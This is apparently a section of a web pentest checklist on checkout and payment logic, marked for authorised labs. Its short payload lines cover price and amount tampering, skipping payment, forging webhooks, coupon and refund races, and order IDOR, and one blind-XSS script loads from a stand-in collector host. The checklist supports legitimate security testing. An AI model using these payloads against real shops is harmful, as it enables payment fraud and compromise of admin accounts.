<!-- status: done -->
## WEB-FXN-14 · Checkout / payment {#web-fxn-14}

> <span class="tag">`[AdvWebPentestChecklist]`</span> · **Teaches back to** [WEB-LOG-01](#web-log-01) · **🔧 Payload bank** [→41](#web-hunt-41) · [→53](#web-hunt-53) · **Checks** 11 (6×P1, 3×P2)

> ⚠ **Lab / authorised use only — can modify data, run code, bypass auth, or disrupt service.** Benign proof only; never run in production.

**Feature focus.** Feature · the purchase pipeline — comprehensive, step-by-step. Benign proof only — stop before completing a real payment. Tooling: Burp (Proxy/Repeater/Turbo Intruder), the gateway's test mode where available.

### Checks (priority order)

#### 🔴 **P1** Final-price tamper post-pricing
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** the price is locked early then re-read at checkout.

1. Let the server price the cart normally (step 1).
2. In the later checkout/commit request, swap the item id to an expensive SKU while keeping step-1's price, or edit qty/price.
3. Confirm the order commits the mismatched cheaper value (stop at the pre-payment quote).

~~~~text
PAYLOAD: step1 price the cart → step2 itemId=EXPENSIVE keeping step1 price
~~~~

**Confirm:** the order commits a mismatched cheaper price.  
**Escalate:** financial.

#### 🔴 **P1** Payment-amount / currency manipulation
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** checkout posts an amount to the gateway.

1. Intercept the pay request; lower the amount, zero it, or switch the currency between the app and the gateway call.
2. Check whether the app re-verifies the actually-paid amount server-side on the callback.

~~~~text
PAYLOAD: amount=1 · total=0 · currency swap app↔gateway
~~~~

**Confirm:** a tampered amount is accepted / not re-verified.  
**Escalate:** pay less than owed.

#### 🔴 **P1** Shipping / tax / fee removal & negative lines
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** totals include adjustable components.

1. Zero or negate shipping, tax, and fees in the checkout request.
2. Add a negative-price line item and re-read the total.

~~~~text
PAYLOAD: shipping=0 · fee=-50 · add line {price:-100}
~~~~

**Confirm:** the server honors a removed/negative component.

#### 🔴 **P1** Skip-payment / state jump
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** checkout is multi-step (cart → pay → confirm → ship).

1. Call /confirm or /complete directly without calling /pay.
2. Replay a captured "paid" request; try reordering (ship before pay).

~~~~text
PAYLOAD: POST /checkout/complete without POST /checkout/pay
~~~~

**Confirm:** the order completes without payment.  
**Escalate:** free goods.

#### 🔴 **P1** Payment-callback / webhook forgery
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** the app trusts a gateway callback to mark an order "paid".

1. Capture the success callback; replay it for your own unpaid order.
2. Check whether the webhook signature is verified; try forging status:paid without a valid signature.

~~~~text
PAYLOAD: replay/forge POST /payment/callback {"status":"paid","order":<MINE>}
~~~~

**Confirm:** you mark an order paid without paying.  
**Escalate:** payment fraud.

#### 🟠 **P2** Coupon / gift-card / store-credit abuse at pay
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** credit is applied at checkout.

1. Reuse / stack codes; apply more store credit than you hold (negative/overflow).
2. Race the redeem in parallel to double-apply.

~~~~text
PAYLOAD: gift-card reuse · store_credit=-999 · parallel redeem
~~~~

**Confirm:** you pay with credit you don't have.

#### 🔴 **P1** Order IDOR (view/modify others' orders)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** order endpoints take an order id.

1. Swap the order id to another user's; read invoice/address/items.
2. Try a status change / cancel / refund against B's order.

~~~~text
PAYLOAD: GET /orders/{B} · POST /orders/{B}/refund
~~~~

**Confirm:** you read or alter another user's order.  
**Escalate:** PII leak / fraud.

#### 🟠 **P2** Refund / chargeback logic
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** a refund flow exists.

1. On your own test order, request a refund larger than paid.
2. Refund then re-use the item; fire parallel refunds to double-refund.

~~~~text
PAYLOAD: refund amount>paid · parallel refund ×N
~~~~

**Confirm:** over-refund / double-refund.

#### 🟠 **P2** Tax-exempt / region / B2B bypass
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** checkout applies tax/region rules.

1. Flip tax_exempt, change billing region/country, or inject a VAT-exempt flag.
2. Re-read the total to confirm tax dropped.

~~~~text
PAYLOAD: {"tax_exempt":true} · country=XX (no-tax region)
~~~~

**Confirm:** tax is improperly removed.  
**Escalate:** financial / compliance.

#### 🟡 **P3** Stored XSS in billing / shipping fields
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** address fields render in admin, invoices, or PDFs.

1. Plant a blind-XSS marker in name/address/company.
2. Wait for an admin/invoice/PDF render (PDF engines often execute JS).

~~~~text
PAYLOAD: address = '"><script src=//YOUR-COLLECTOR/x.js></script>
~~~~

**Confirm:** the collector fires in a staff/PDF context.  
**Escalate:** admin XSS.

#### Named exploit chains (disclosed reports)
<span class="tag">`[AdvWebPentestChecklist]`</span>

1. Real chains from disclosed HackerOne reports. Observe/recon freely; green-light before any state-changing exploit step, prove benignly, then stop — never complete a real payment.
